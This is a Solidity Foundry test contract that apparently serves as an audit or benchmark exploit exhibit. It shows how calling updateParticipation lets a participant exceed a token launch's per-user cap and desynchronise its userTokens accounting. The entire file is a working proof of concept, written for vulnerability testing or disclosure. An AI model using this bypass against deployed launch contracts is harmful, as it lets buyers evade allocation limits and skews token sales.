// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_252_L00_r3 is ExhibitHarness {
    bytes32 constant GROUP_ID = keccak256("exploit-group");
    bytes32 constant USER_ID = keccak256("attacker-user");
    bytes32 constant PART_ID_1 = keccak256("part-1");
    bytes32 constant PART_ID_2 = keccak256("part-2");

    function exploit() internal override {
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);

        _createGroup();
        _fundAttacker(attacker);
        _participate(attacker);
        _update(attacker);

        ParticipationInfo memory info = launch.getParticipationInfo(PART_ID_2);
        uint256 recorded = launch.getUserTokensByLaunchGroup(GROUP_ID, USER_ID);
        uint256 maxPerUser = launch.getLaunchGroupSettings(GROUP_ID).maxTokenAmountPerUser;

        assertGt(info.tokenAmount, maxPerUser, "max per user not bypassed");
        assertEq(recorded, 2500e18, "userTokens not distorted");
        assertTrue(info.tokenAmount != recorded, "userTokens tracks tokenAmount");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            maxTokenAllocation: 10000e18,
            finalizesAtParticipation: false,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _fundAttacker(address attacker) private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 2000e18);
    }

    function _participate(address attacker) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 500e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update(address attacker) private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 4000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 1500e18);
        launch.updateParticipation(req, sig);
        vm.stopPrank();
    }
}
